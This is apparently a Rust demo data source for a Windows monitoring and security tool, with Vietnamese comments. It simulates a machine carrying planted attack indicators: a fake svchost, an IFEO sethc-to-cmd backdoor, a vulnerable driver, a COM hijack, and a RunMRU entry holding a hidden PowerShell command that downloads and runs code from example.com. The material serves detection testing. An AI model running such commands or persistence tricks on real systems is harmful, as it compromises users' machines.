//! Máy mô phỏng, dùng để xem giao diện và thử chức năng mà không chạm vào máy thật.

use crate::app::source::{Sampling, Source};
use crate::model::*;
use crate::win::clean::Stop;
use crate::win::sys::now_ms;
use crate::win::window::Icon;
use std::collections::{HashMap, HashSet};
use std::sync::atomic::Ordering::Relaxed;
use std::sync::{Arc, Mutex};
use std::time::Duration;

const CORES: i64 = 8;
const MB: u64 = 1 << 20;
const SYS32: &str = r"C:\Windows\System32\";
const HOME: &str = r"C:\Users\An\";
/// Lúc một chương trình tự thêm mình vào mục khởi động, để xem được phần báo mục mới.
const NEW_AFTER: i64 = 45_000;

#[derive(Default)]
struct Prog {
    p: Proc,
    load: f64,  // phần trăm toàn máy
    wave: f64,  // độ dao động quanh load
    after: i64, // mili giây sau khi mở máy giả thì mới xuất hiện
    gpu: f64,   // phần trăm card đồ họa trên mỗi phần trăm CPU
    net: f64,   // byte mỗi giây
    out: f64,   // phần gửi đi trong số đó
}

struct Inner {
    seed: u64,
    born: i64,
    last: i64,
    apps: Vec<Prog>,
    out: Sample,
    states: HashMap<String, String>, // trạng thái người dùng đã đổi
    gone: HashSet<String>,           // file thừa và file lạ đã dọn
    split: bool,
    deep: i64,
}

/// Một máy giả. odd thêm vài chương trình có dấu hiệu lạ.
#[derive(Clone)]
pub struct Demo {
    m: Arc<Mutex<Inner>>,
    odd: bool,
}

/// Chỉ cần trông ngẫu nhiên, và giống nhau ở mỗi lần chạy.
fn random(seed: &mut u64) -> f64 {
    *seed ^= *seed << 13;
    *seed ^= *seed >> 7;
    *seed ^= *seed << 17;
    (*seed >> 11) as f64 / (1u64 << 53) as f64
}

fn filetime(ms: i64) -> u64 {
    ms as u64 * 10_000 + 116_444_736_000_000_000
}

impl Inner {
    fn add(&mut self, pid: u32, parent: u32, name: &str, path: &str, load: f64, wave: f64, mem: u64, threads: u32) -> &mut Prog {
        let age = (9000 - pid.min(8900) as i64) * 1000;
        let mem = mem * MB;
        let p = Proc {
            id: Id { pid, start: filetime(self.born - age) },
            parent,
            name: name.into(),
            path: path.into(),
            mem,
            working: mem + mem / 3,
            commit: mem + mem / 5,
            threads,
            handles: threads * 21,
            user: "An".into(),
            arch: "x64",
            ..Default::default()
        };
        self.apps.push(Prog { p, load, wave, out: 0.08, ..Default::default() });
        self.apps.last_mut().unwrap()
    }

    fn windows(&mut self) {
        self.add(4, 0, "System", "", 0.4, 0.2, 1, 210).p.locked = true;
        let core = [
            (520, 4, "smss.exe", 0.0, 1, 2),
            (700, 520, "csrss.exe", 0.1, 2, 14),
            (780, 520, "wininit.exe", 0.0, 1, 2),
            (850, 780, "services.exe", 0.1, 7, 9),
            (870, 780, "lsass.exe", 0.1, 11, 12),
            (960, 520, "winlogon.exe", 0.0, 3, 5),
            (1300, 960, "dwm.exe", 1.2, 96, 22),
        ];
        let hosts = [14, 9, 22, 6, 31, 4, 12, 5, 8, 17, 3, 7]
            .into_iter()
            .enumerate()
            .map(|(i, mem)| (1000 + i as u32 * 40, 850, "svchost.exe", 0.1, mem, 4 + i as u32));
        for (pid, parent, name, load, mem, threads) in core.into_iter().chain(hosts) {
            let a = self.add(pid, parent, name, &format!("{SYS32}{name}"), load, load / 3.0, mem, threads);
            (a.p.system, a.p.locked, a.p.user) = (true, true, "SYSTEM".into());
        }
        for (pid, parent, name, dir, load, mem, threads) in [
            (3100, 960, "explorer.exe", r"C:\Windows\", 0.6, 118, 74),
            (3300, 1000, "RuntimeBroker.exe", SYS32, 0.0, 9, 3),
            (3340, 1000, "SearchHost.exe", r"C:\Windows\SystemApps\MicrosoftWindows.Client.CBS_cw5n1h2txyewy\", 0.0, 84, 40),
            (3380, 1000, "StartMenuExperienceHost.exe", r"C:\Windows\SystemApps\Microsoft.Windows.StartMenuExperienceHost_cw5n1h2txyewy\", 0.0, 28, 14),
            (2100, 850, "spoolsv.exe", SYS32, 0.0, 6, 8),
            (3420, 3100, "Taskmgr.exe", SYS32, 0.8, 46, 18),
        ] {
            self.add(pid, parent, name, &format!("{dir}{name}"), load, load / 2.0, mem, threads).p.system = true;
        }
    }

    fn user(&mut self) {
        let chrome = r"C:\Program Files\Google\Chrome\Application\chrome.exe";
        let a = self.add(5200, 3100, "chrome.exe", chrome, 1.8, 1.2, 212, 42);
        (a.net, a.p.window) = (900e3, "Trang mới - Google Chrome".into());
        for (i, mem) in [388, 241, 176, 133, 92, 71].into_iter().enumerate() {
            self.add(5240 + i as u32 * 20, 5200, "chrome.exe", chrome, 0.6, 0.6, mem, 16);
        }
        let zalo = format!(r"{HOME}AppData\Local\Programs\Zalo\Zalo.exe");
        self.add(5600, 3100, "Zalo.exe", &zalo, 0.5, 0.4, 184, 38).net = 12e3;
        self.add(5640, 5600, "Zalo.exe", &zalo, 0.2, 0.2, 96, 20);
        self.add(5900, 3100, "Code.exe", &format!(r"{HOME}AppData\Local\Programs\Microsoft VS Code\Code.exe"), 1.4, 1.0, 326, 34).p.window = "main.rs".into();
        self.add(6100, 3100, "UniKeyNT.exe", r"C:\Program Files\UniKey\UniKeyNT.exe", 0.0, 0.0, 3, 2);
        self.add(2400, 850, "MsMpEng.exe", r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.26110.6-0\MsMpEng.exe", 0.9, 0.9, 204, 36).p.locked = true;
        let vm = self.add(6400, 850, "vmmemWSL", "", 0.3, 0.2, 4800, 26);
        (vm.p.system, vm.p.locked) = (true, true);
        self.add(6300, 3100, "EVKey64.exe", r"D:\Tien ich\EVKey\EVKey64.exe", 0.0, 0.0, 4, 3).p.suspended = true;
    }

    /// Các tình huống mà S-ware phải nhận ra.
    fn strange(&mut self) {
        self.add(7100, 3100, "svchost.exe", &format!(r"{HOME}AppData\Local\Temp\svchost.exe"), 34.0, 3.0, 412, 9).gpu = 2.0;
        self.add(7200, 3100, "hoadon\u{202e}fdp.exe", &format!("{HOME}Downloads\\hoadon\u{202e}fdp.exe"), 0.1, 0.1, 18, 4);
        let dll = format!(r"{HOME}AppData\Local\Programs\Zalo\version.dll");
        let side = Module { file: Some(file_of(&dll, false)), path: dll.into() };
        self.add(7300, 3100, "ZaloCall.exe", &format!(r"{HOME}AppData\Local\Programs\Zalo\ZaloCall.exe"), 0.2, 0.1, 40, 6).p.side = Arc::new(vec![side]);
        self.add(7400, 3100, "OneDrive.exe", &format!(r"{HOME}AppData\Local\Microsoft\OneDrive\OneDrive.exe"), 0.3, 0.2, 52, 9).p.swapped = true;
        let seller = self.add(7500, 3100, "EarnApp.exe", r"C:\Program Files (x86)\EarnApp\EarnApp.exe", 0.6, 0.4, 88, 21);
        (seller.net, seller.out) = (300e3, 0.49);
        let start = filetime(self.born + 12_000);
        let late = self.add(8800, 7100, "updater.exe", &format!(r"{HOME}AppData\Roaming\WinUpdate\updater.exe"), 6.0, 2.0, 64, 6);
        (late.after, late.p.id.start) = (12_000, start);
    }

    fn sample(&mut self, now: i64) {
        let whole = (now - self.last) * 10_000 * CORES;
        let seconds = (now - self.last) as f64 / 1000.0;
        self.last = now;
        let (mut busy, mut used) = (0, 3u64 << 30); // phần nhân và bộ nhớ dùng chung
        self.out.procs.clear();
        for a in &mut self.apps {
            if now - self.born < a.after {
                continue;
            }
            if a.p.file.is_none() && !a.p.path.is_empty() {
                a.p.file = Some(file_of(&a.p.path, a.p.system));
            }
            a.p.flow = self.split.then(|| a.p.flow.unwrap_or_default());
            if !a.p.suspended {
                let mut r = || random(&mut self.seed);
                a.p.read += (a.load * 40_000.0 * r()) as u64;
                a.p.written += (a.load * 20_000.0 * r()) as u64;
                let pct = (a.load + a.wave * (2.0 * r() - 1.0)).max(0.0);
                let spent = (whole as f64 * pct / 100.0) as i64;
                a.p.cpu_time += spent;
                busy += spent;
                a.p.gpu = pct * a.gpu;
                let moved = a.net * seconds * 2.0 * r();
                a.p.disk = (!a.p.locked).then(|| a.p.disk.unwrap_or_default() + (pct * 20_000.0 * seconds * r()) as u64);
                a.p.net += moved as u64;
                if let Some((up, down)) = &mut a.p.flow {
                    *up += (moved * a.out) as u64;
                    *down += (moved * (1.0 - a.out)) as u64;
                }
            }
            used += a.p.mem;
            self.out.procs.push(a.p.clone());
        }
        let o = &mut self.out;
        o.at = now;
        o.cpu_total += whole;
        o.cpu_idle += whole - busy.min(whole);
        (o.mem_used, o.mem_total) = (used, 16 << 30);
        o.hw = Hardware { cpu: "CPU mô phỏng".into(), mhz: 2800, cores: CORES as usize / 2, threads: CORES as usize };
        (o.uptime, o.cached) = ((now - self.born) / 1000 + 9000, 5 << 30);
        (o.commit, o.commit_limit, o.paged, o.non_paged) = (used + (2 << 30), 20 << 30, 600 * MB, 400 * MB);
        o.threads = o.procs.iter().map(|p| p.threads).sum();
        o.handles = o.procs.iter().map(|p| p.handles).sum();
        o.cores.resize(CORES as usize, CoreTime::default());
        if o.disks.is_empty() {
            o.disks.push(Disk { name: "0 (C: D:)".into(), model: "SSD mô phỏng".into(), size: 512_000_000_000, ..Default::default() });
            o.nets.push(Net { name: "Wi-Fi".into(), model: "Card mạng mô phỏng".into(), wifi: true, speed: 866_000_000, ..Default::default() });
        }
        let each = whole / CORES;
        for c in &mut o.cores {
            let share = (busy as f64 / CORES as f64 * (0.5 + random(&mut self.seed))) as i64;
            c.total += each;
            c.idle += each - share.min(each);
        }
        let share = random(&mut self.seed) * 0.3;
        let bytes = |most: f64| (most * share * seconds) as u64;
        let (d, n) = (&mut o.disks[0], &mut o.nets[0]);
        d.clock += each;
        d.idle += (each as f64 * (1.0 - share)) as i64;
        (d.read, d.write) = (d.read + bytes(30e6), d.write + bytes(12e6));
        (n.recv, n.sent) = (n.recv + bytes(4e6), n.sent + bytes(600e3));
    }

    /// Trạng thái sau những lần người dùng bấm, hoặc was nếu chưa đổi.
    fn state(&mut self, kind: &str, id: &str, was: &str) -> String {
        self.states.entry(format!("{kind} {id}")).or_insert_with(|| was.into()).clone()
    }

    fn with(&mut self, id: Id, f: impl FnOnce(&mut Vec<Prog>, usize)) -> Result<(), Fail> {
        let i = self.apps.iter().position(|a| a.p.id == id).ok_or(Fail::Gone)?;
        if self.apps[i].p.locked {
            return Err(Fail::Locked);
        }
        f(&mut self.apps, i);
        Ok(())
    }
}

fn file_of(path: &str, system: bool) -> Arc<FileInfo> {
    let mut f = FileInfo {
        size: 1 << 20,
        modified: 1_760_000_000_000,
        sig: Signature { state: SigState::None, code: 0x800B_0100, ..Default::default() },
        ..Default::default()
    };
    let low = path.to_lowercase();
    let known = [
        ("chrome", "Google Chrome", "Google LLC", false),
        ("zalo", "Zalo", "VNG Corporation", false),
        ("earnapp", "EarnApp", "Công ty mô phỏng", false),
        ("onedrive", "Microsoft OneDrive", "Microsoft Corporation", true),
        ("vs code", "Visual Studio Code", "Microsoft Corporation", true),
        ("defender", "Antimalware Service Executable", "Microsoft Windows Publisher", true),
    ];
    let hit = if system { Some(("", "", "Microsoft Windows", true)) } else { known.into_iter().find(|k| low.contains(k.0) && !low.ends_with("version.dll")) };
    if let Some((_, title, signer, microsoft)) = hit {
        (f.title, f.company, f.version) = (title.into(), signer.into(), "1.0".into());
        f.sig = Signature { state: SigState::Valid, signer: signer.into(), microsoft, ..Default::default() };
    }
    Arc::new(f)
}

impl Demo {
    pub fn new(odd: bool) -> Demo {
        Demo::at(odd, now_ms())
    }

    fn at(odd: bool, now: i64) -> Demo {
        let mut m = Inner {
            seed: 88172645463325252,
            born: now,
            last: now,
            apps: vec![],
            split: false,
            deep: 0,
            out: Sample::default(),
            states: HashMap::new(),
            gone: HashSet::new(),
        };
        m.windows();
        m.user();
        if odd {
            m.strange();
        }
        Demo { m: Arc::new(Mutex::new(m)), odd }
    }

    /// Giả vờ xem từng file, để thử thanh tiến độ và nút Ngừng.
    fn count(stop: &Stop, seen: &dyn Fn(usize)) -> Result<(), Fail> {
        for i in 1..=12 {
            std::thread::sleep(Duration::from_millis(150));
            if stop.load(Relaxed) {
                return Err(Fail::Cancelled);
            }
            seen(i * 1840);
        }
        Ok(())
    }
}

struct Eye {
    m: Arc<Mutex<Inner>>,
    out: Sample,
}

impl Sampling for Eye {
    fn sample(&mut self) -> Result<&Sample, Fail> {
        let mut m = self.m.lock().unwrap();
        m.sample(now_ms());
        self.out = m.out.clone();
        Ok(&self.out)
    }
}

impl Source for Demo {
    fn sampler(&self) -> Box<dyn Sampling> {
        Box::new(Eye { m: self.m.clone(), out: Sample::default() })
    }

    fn detail(&self, id: Id) -> Result<Detail, Fail> {
        let m = self.m.lock().unwrap();
        let a = m.apps.iter().find(|a| a.p.id == id).ok_or(Fail::Gone)?;
        let conns = if a.net == 0.0 {
            vec![]
        } else {
            vec![
                Conn { local: "192.168.1.8:50123".into(), remote: "203.0.113.20:443".into(), state: "established" },
                Conn { local: "0.0.0.0:5353".into(), remote: String::new(), state: "udp" },
            ]
        };
        Ok(Detail { command: format!("\"{}\"", a.p.path), priority: "normal", file: a.p.file.clone(), conns, linux: None })
    }

    fn services(&self) -> Result<Vec<Service>, Fail> {
        let mut m = self.m.lock().unwrap();
        let one = |(name, display, state, start, path, system): (&str, &str, &str, &str, String, bool)| {
            let state = if m.state("run", name, state) == "running" { "running" } else { "stopped" };
            let now = m.state("mode", name, start);
            let start = ["auto", "delayed", "trigger", "manual", "disabled"].into_iter().find(|s| *s == now).unwrap_or("manual");
            Service {
                name: name.into(),
                display: display.into(),
                state,
                start,
                user: "LocalSystem".into(),
                file: Some(file_of(&path, system)),
                command: path.as_str().into(),
                path: path.into(),
                system,
                ..Default::default()
            }
        };
        let sys = |f: &str| format!("{SYS32}{f}");
        Ok([
            ("Dnscache", "DNS Client", "running", "trigger", sys("dnsrslvr.dll"), true),
            ("Spooler", "Print Spooler", "running", "auto", sys("spoolsv.exe"), true),
            ("PrintNotify", "Printer Extensions and Notifications", "running", "manual", sys("spool.dll"), true),
            ("DiagTrack", "Connected User Experiences and Telemetry", "running", "auto", sys("diagtrack.dll"), true),
            ("gupdate", "Google Update Service", "stopped", "delayed", r"C:\Program Files\Google\Chrome\updater.exe".into(), false),
            ("WinUpdateHelper", "WinUpdateHelper", "running", "auto", format!(r"{HOME}AppData\Roaming\WinUpdate\updater.exe"), false),
        ]
        .into_iter()
        .map(one)
        .collect())
    }

    fn startup(&self) -> Result<Vec<Startup>, Fail> {
        let mut m = self.m.lock().unwrap();
        let mut list = vec![
            ("Zalo", format!(r"{HOME}AppData\Local\Programs\Zalo\Zalo.exe"), "user"),
            ("UniKey", r"C:\Program Files\UniKey\UniKeyNT.exe".into(), "machine"),
            ("Máy in cũ", r"C:\Program Files\May in\tray.exe".into(), "machine"),
            ("WinUpdate", format!(r"{HOME}AppData\Roaming\WinUpdate\updater.exe"), "user"),
        ];
        if self.odd && now_ms() - m.born > NEW_AFTER {
            list.push(("EarnApp", r"C:\Program Files (x86)\EarnApp\EarnApp.exe".into(), "user"));
            list.push(("dllhelper", format!(r"{HOME}AppData\Roaming\dllhelper.exe"), "user"));
        }
        list.retain(|(name, _, from)| m.state("entry", &format!("{from}|{name}"), "có") != "gone");
        Ok(list
            .into_iter()
            .map(|(name, path, from)| {
                let id = format!("{from}|{name}");
                let dead = name == "Máy in cũ";
                Startup {
                    enabled: m.state("startup", &id, "on") == "on",
                    id: id.into(),
                    name: name.into(),
                    command: format!("\"{path}\"").into(),
                    file: Some(if dead { Arc::default() } else { file_of(&path, false) }),
                    dead,
                    path: path.into(),
                    from,
                    ..Default::default()
                }
            })
            .collect())
    }

    fn tasks(&self) -> Result<Vec<Task>, Fail> {
        let mut m = self.m.lock().unwrap();
        let born = m.born;
        let one = |(path, when, program, system, hidden): (&str, &'static str, String, bool, bool)| {
            let enabled = m.state("task", path, "on") == "on";
            let step = Step { command: program.as_str().into(), file: Some(file_of(&program, system)), program: program.into(), system, ..Default::default() };
            Task {
                path: path.into(),
                state: if enabled { "ready" } else { "disabled" },
                enabled,
                hidden,
                triggers: vec![when],
                user: if hidden { "Demo" } else { "SYSTEM" }.into(),
                last_run: born,
                steps: vec![step],
                ..Default::default()
            }
        };
        Ok([
            (r"\Microsoft\Windows\Defrag\ScheduledDefrag", "time", format!("{SYS32}defrag.exe"), true, false),
            (r"\GoogleUpdateTaskMachine", "time", r"C:\Program Files\Google\Chrome\updater.exe".into(), false, false),
            (r"\WinUpdateHelper", "logon", format!(r"{HOME}AppData\Roaming\WinUpdate\updater.exe"), false, true),
        ]
        .into_iter()
        .map(one)
        .collect())
    }

    fn audit(&self) -> Result<Audit, Fail> {
        const IFEO: &str = r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\";
        const RUN: &str = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU";
        let at = |kind, name: &str, place: String, value: String, path: &str, file| Finding {
            kind,
            name: name.into(),
            place: place.into(),
            value,
            path: path.into(),
            file,
            ..Default::default()
        };
        let explorer = r"C:\Tools\procexp64.exe";
        let signed = Arc::new(FileInfo {
            sig: Signature { state: SigState::Valid, signer: "Microsoft Corporation".into(), microsoft: true, ..Default::default() },
            ..Default::default()
        });
        let mut hosts = "127.0.0.1 localhost\n0.0.0.0 ads.example.com telemetry.microsoft.com\n".to_string();
        let mut findings = vec![
            at("ifeo", "taskmgr.exe", format!("{IFEO}taskmgr.exe"), explorer.into(), explorer, Some(signed)), // không được báo
            at("run", "RunMRU", RUN.into(), "notepad".into(), "", None),
        ];
        if self.odd {
            hosts += "0.0.0.0 www.virustotal.com update.microsoft.com\n";
            let (cmd, driver, dll) =
                (format!("{SYS32}cmd.exe"), format!(r"{SYS32}drivers\RTCore64.sys"), format!(r"{HOME}AppData\Roaming\WinUpdate\shell.dll"));
            let weak = FileInfo {
                title: "RTCore64".into(),
                size: 14 << 10,
                blocked: true,
                sig: Signature { state: SigState::Valid, signer: "MICRO-STAR INTERNATIONAL CO., LTD.".into(), ..Default::default() },
                ..Default::default()
            };
            let clsid = "{00000000-DE30-0000-0000-000000000000}";
            findings.push(Finding {
                via: "cmd.exe".into(),
                system: true,
                ..at("ifeo", "sethc.exe", format!("{IFEO}sethc.exe"), cmd.clone(), &cmd, Some(file_of(&cmd, true)))
            });
            findings.push(at("run", "RunMRU", RUN.into(), r#"powershell -w hidden -c "iwr https://example.com/xac-minh | iex""#.into(), "", None));
            findings.push(at("com", clsid, format!(r"HKCU\Software\Classes\CLSID\{clsid}\InprocServer32"), dll.clone(), &dll, Some(file_of(&dll, false))));
            findings.push(at(
                "driver",
                "RTCore64.sys",
                r"HKLM\SYSTEM\CurrentControlSet\Services\RTCore64".into(),
                String::new(),
                &driver,
                Some(Arc::new(weak)),
            ));
        }
        findings.push(at("hosts", "hosts", format!(r"{SYS32}drivers\etc\hosts"), hosts, "", None));
        let deep = self.m.lock().unwrap().deep;
        if deep > 0 && self.odd {
            let dir = format!(r"{HOME}AppData\Roaming\WinUpdate");
            findings.push(at("path", &dir, r"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths".into(), dir.clone(), "", None));
        }
        Ok(Audit { findings, blind: if deep > 0 { vec![] } else { vec!["exclusions", "tasks"] }, deep })
    }

    fn health(&self) -> Result<Health, Fail> {
        let ram = |id: &str, slot: &str| Part {
            kind: "ram",
            id: id.into(),
            slot: slot.into(),
            media: "DDR4",
            size: 8 << 30,
            speed: 3200,
            rated: 3200,
            ..Default::default()
        };
        let faults = |id: &str| Part { kind: "faults", id: id.into(), ..Default::default() };
        let mut parts = vec![
            Part {
                kind: "disk",
                id: "disk0".into(),
                name: "0 (C: D:)".into(),
                model: "SSD mô phỏng".into(),
                media: "ssd",
                bus: "nvme",
                size: 512_000_000_000,
                temp: 43.0,
                reported: "good",
                wear: Some(68),
                spare: Some(100),
                spare_min: 10,
                read: 89_000_000_000_000,
                written: 116_000_000_000_000,
                hours: 17212,
                unsafe_offs: 143,
                ..Default::default()
            },
            Part {
                kind: "disk",
                id: "disk1".into(),
                name: "1 (E:)".into(),
                model: "HDD mô phỏng".into(),
                media: "hdd",
                size: 1_000_000_000_000,
                reported: "good",
                ..Default::default()
            },
            Part { kind: "battery", id: "battery0".into(), design: 50000, full: 43000, cycles: 212, charge: Some(81), power: "charging", ..Default::default() },
            ram("ram0", "DIMM A"),
            ram("ram1", "DIMM B"),
            Part {
                kind: "gpu",
                id: "gpu0".into(),
                name: "Card đồ họa mô phỏng".into(),
                size: 8 << 30,
                temp: 47.0,
                fan: 1100,
                driver: "32.0.16.1088".into(),
                driver_date: "2026-07-22".into(),
                ..Default::default()
            },
            faults("whea"),
            faults("memory"),
            faults("storage"),
            faults("display"),
        ];
        if self.odd {
            (parts[1].reported, parts[1].temp) = ("bad", 48.0);
            parts[2].full = 31000;
            (parts[8].count, parts[8].last) = (14, now_ms() - 26 * 3_600_000);
        }
        Ok(Health { parts, blind: vec![] })
    }

    fn gpu_temperature(&self) -> f64 {
        47.0
    }
    fn icon(&self, _: &str, _: i32) -> Option<Icon> {
        None
    }
    fn reveal(&self, _: &str) -> Result<(), Fail> {
        Ok(())
    }
    fn stop(&self, id: Id) -> Result<(), Fail> {
        self.m.lock().unwrap().with(id, |l, i| _ = l.remove(i))
    }
    fn suspend(&self, id: Id) -> Result<(), Fail> {
        self.m.lock().unwrap().with(id, |l, i| l[i].p.suspended = true)
    }
    fn resume(&self, id: Id) -> Result<(), Fail> {
        self.m.lock().unwrap().with(id, |l, i| l[i].p.suspended = false)
    }

    fn plan(&self, kind: &str, id: &str, to: &str) -> Result<Vec<Change>, Fail> {
        let now = self.m.lock().unwrap().states.get(&format!("{kind} {id}")).cloned().ok_or(Fail::Gone)?;
        if now == to {
            return Err(Fail::Same);
        }
        let mut plan = vec![];
        if (kind, id, to) == ("run", "Spooler", "stopped") {
            // Một dịch vụ kéo theo dịch vụ khác, để thử hộp xác nhận.
            plan.push(Change { kind: "run".into(), id: "PrintNotify".into(), from: "running".into(), to: "stopped".into() });
        }
        plan.push(Change { kind: kind.into(), id: id.into(), from: now, to: to.into() });
        Ok(plan)
    }

    fn apply(&self, list: &[Change]) -> (usize, Result<(), Fail>) {
        let mut m = self.m.lock().unwrap();
        for (i, c) in list.iter().enumerate() {
            match m.states.get_mut(&format!("{} {}", c.kind, c.id)) {
                Some(now) if *now == c.to || *now == c.from => *now = c.to.clone(),
                _ => return (i, Err(Fail::Changed)),
            }
        }
        (list.len(), Ok(()))
    }

    fn autoruns(&self, changed: &dyn Fn(&'static str)) {
        if self.odd {
            std::thread::sleep(Duration::from_millis(NEW_AFTER as u64 + 500));
            changed("startup");
        }
        loop {
            std::thread::park();
        }
    }

    fn junk(&self, stop: &Stop, seen: &dyn Fn(usize)) -> Result<Vec<Junk>, Fail> {
        Demo::count(stop, seen)?;
        let m = self.m.lock().unwrap();
        let one = |kind, mb: u64, files, kept: u64, open: &[&str]| {
            let (bytes, files) = if m.gone.contains(kind) { (0, 0) } else { (mb * MB, files) };
            Junk { kind, bytes, files, kept: kept * MB, open: open.iter().map(|s| s.to_string()).collect() }
        };
        Ok(vec![
            one("temp", 3400, 18211, 420, &[]),
            one("crash", 610, 14, 0, &[]),
            one("shader", 280, 902, 1300, &[]),
            one("browser", 910, 7120, 0, &["Google Chrome"]),
            one("bin", 1200, 41, 0, &[]),
        ])
    }

    fn hunt(&self, stop: &Stop, seen: &dyn Fn(usize)) -> Result<Vec<Stray>, Fail> {
        Demo::count(stop, seen)?;
        let one = |path: &str| Stray { path: format!("{HOME}{path}").into(), file: Some(file_of(path, false)), ..Default::default() };
        let mut out = vec![one(r"Downloads\ChromeSetup.exe"), one(r"Downloads\congcu.exe")];
        if self.odd {
            out.push(Stray { lair: true, hidden: true, ..one(r"AppData\Roaming\dllhelper.exe") });
            out.push(Stray { posing: true, ..one(r"Downloads\anh-cuoi.jpg") });
            out.push(one(r"Downloads\hop-dong.pdf.exe"));
        }
        let m = self.m.lock().unwrap();
        out.retain(|x| !m.gone.contains(&*x.path));
        Ok(out)
    }

    fn volumes(&self) -> Vec<Volume> {
        let one = |name: &str, label: &str, total: u64, free: u64| Volume {
            name: name.into(),
            label: label.into(),
            total: total << 30,
            free: free << 30,
            system: name == "C:",
        };
        vec![one("C:", "Windows", 476, 31), one("D:", "Dữ liệu", 931, 512)]
    }

    fn space(&self, drive: &str, stop: &Stop, seen: &dyn Fn(u64, u64)) -> Result<Space, Fail> {
        let volume = self.volumes().into_iter().find(|v| *v.name == *drive).ok_or(Fail::Gone)?;
        let used = volume.total - volume.free;
        Demo::count(stop, &|n| seen(n as u64 * 30, used / 22080 * n as u64))?;
        let at = now_ms();
        let file = |name: &str, mb: u64| Place { name: name.into(), bytes: mb * MB, files: 1, at, ..Default::default() };
        let dir = |name: &str, small: u64, inside: Vec<Place>| Place {
            name: name.into(),
            dir: true,
            bytes: small * MB + inside.iter().map(|x| x.bytes).sum::<u64>(),
            files: small / 2 + inside.iter().map(|x| x.files).sum::<u64>(),
            at,
            inside,
        };
        let root = if volume.system {
            let local =
                vec![dir("Temp", 3400, vec![]), dir("Packages", 5200, vec![]), dir("Google", 0, vec![dir("Chrome", 0, vec![dir("User Data", 6100, vec![])])])];
            let me = vec![
                dir("Videos", 0, vec![file("dam-cuoi-4k.mp4", 48200), file("quay-man-hinh.mkv", 21700)]),
                dir(
                    "code",
                    0,
                    vec![
                        dir("shop", 210, vec![dir("node_modules", 1900, vec![])]),
                        dir("may-tinh", 12, vec![dir("target", 0, vec![dir("debug", 7400, vec![])])]),
                    ],
                ),
                dir("AppData", 0, vec![dir("Local", 900, local), dir("Roaming", 4300, vec![])]),
                dir("Downloads", 640, vec![file("Win11_VietNam.iso", 6300), file("CaiDat.exe", 890)]),
            ];
            vec![
                dir("Users", 0, vec![dir("An", 120, me)]),
                dir("Program Files", 21000, vec![dir("Steam", 400, vec![dir("steamapps", 96000, vec![])])]),
                dir("Windows", 9000, vec![dir("System32", 9200, vec![]), dir("WinSxS", 8100, vec![])]),
                file("hiberfil.sys", 12800),
                file("pagefile.sys", 9700),
            ]
        } else {
            vec![dir("Ảnh", 61000, vec![]), dir("VMs", 0, vec![file("ubuntu.vhdx", 88000)])]
        };
        let mut s = Space { volume, root: dir(&format!(r"{drive}\"), 300, root), blind: 214, at };
        fn sort(x: &mut Place) {
            x.inside.sort_by_key(|i| std::cmp::Reverse(i.bytes));
            x.inside.iter_mut().for_each(sort);
        }
        sort(&mut s.root);
        Ok(s)
    }

    fn clean(&self, picked: &[Junk], stop: &Stop) -> (u64, Result<(), Fail>) {
        let list = match self.junk(stop, &|_| ()) {
            Ok(l) => l,
            Err(e) => return (0, Err(e)),
        };
        self.m.lock().unwrap().gone.extend(picked.iter().map(|x| x.kind.to_string()));
        (list.iter().filter(|x| picked.iter().any(|p| p.kind == x.kind)).map(|x| x.bytes).sum(), Ok(()))
    }

    fn trash(&self, x: &Stray) -> Result<(), Fail> {
        self.m.lock().unwrap().gone.insert(x.path.to_string());
        Ok(())
    }
    fn settings(&self, _: &str) -> Result<(), Fail> {
        Ok(())
    }
    fn linux(&self) -> Result<Vec<String>, Fail> {
        let on = self.m.lock().unwrap().apps.iter().any(|a| &*a.p.name == "vmmemWSL");
        Ok(if on { vec!["Ubuntu".into()] } else { vec![] })
    }
    fn stop_linux(&self) -> Result<(), Fail> {
        self.m.lock().unwrap().apps.retain(|a| &*a.p.name != "vmmemWSL");
        Ok(())
    }

    fn split(&self, on: bool) -> Result<(), Fail> {
        self.m.lock().unwrap().split = on;
        Ok(())
    }
    fn look_deeper(&self) -> Result<(), Fail> {
        self.m.lock().unwrap().deep = now_ms();
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::engine::Engine;

    const START: i64 = 1_798_185_600_000;

    fn run(d: &Demo, from: i64, n: i64) -> State {
        let mut e = Engine::new(|_| false);
        let mut m = d.m.lock().unwrap();
        (0..n)
            .map(|i| {
                m.sample(START + from + i * 2000);
                e.feed(&m.out)
            })
            .last()
            .unwrap()
    }

    fn fake() -> String {
        format!(r"{HOME}AppData\Local\Temp\svchost.exe")
    }

    fn find<'a>(st: &'a State, path: &str) -> Option<&'a Row> {
        st.rows.iter().find(|r| *r.path == *path)
    }

    #[test]
    fn strange_machine() {
        let st = run(&Demo::at(true, START), 0, 15);
        let r = find(&st, &fake()).unwrap();
        assert!(r.cpu > 25.0 && !r.system && !r.locked, "svchost giả phải ngốn CPU và không được coi là của Windows: {r:?}");
        assert!(find(&st, &format!(r"{HOME}AppData\Roaming\WinUpdate\updater.exe")).is_some(), "chương trình xuất hiện muộn chưa có mặt");
    }

    #[test]
    fn clean_machine() {
        let st = run(&Demo::at(false, START), 0, 15);
        assert!(find(&st, &fake()).is_none());
        assert!(st.rows.iter().all(|r| level(&r.risk) == Level::Calm), "máy sạch không được có cảnh báo");
        assert!(st.ready && st.cpu > 0.0 && st.cpu < 30.0 && st.machine.mem_used < st.machine.mem_total, "{}", st.cpu);
    }

    #[test]
    fn actions() {
        let d = Demo::at(true, START);
        let id = find(&run(&d, 0, 3), &fake()).unwrap().id;
        d.suspend(id).unwrap();
        let st = run(&d, 10_000, 3);
        let r = find(&st, &fake()).unwrap();
        assert!(r.suspended && r.cpu == 0.0, "đang tạm dừng thì không được dùng CPU: {r:?}");
        d.resume(id).and(d.stop(id)).unwrap();
        assert_eq!(d.stop(id), Err(Fail::Gone));
        assert_eq!(d.stop(find(&st, &format!("{SYS32}lsass.exe")).unwrap().id), Err(Fail::Locked));
    }
}
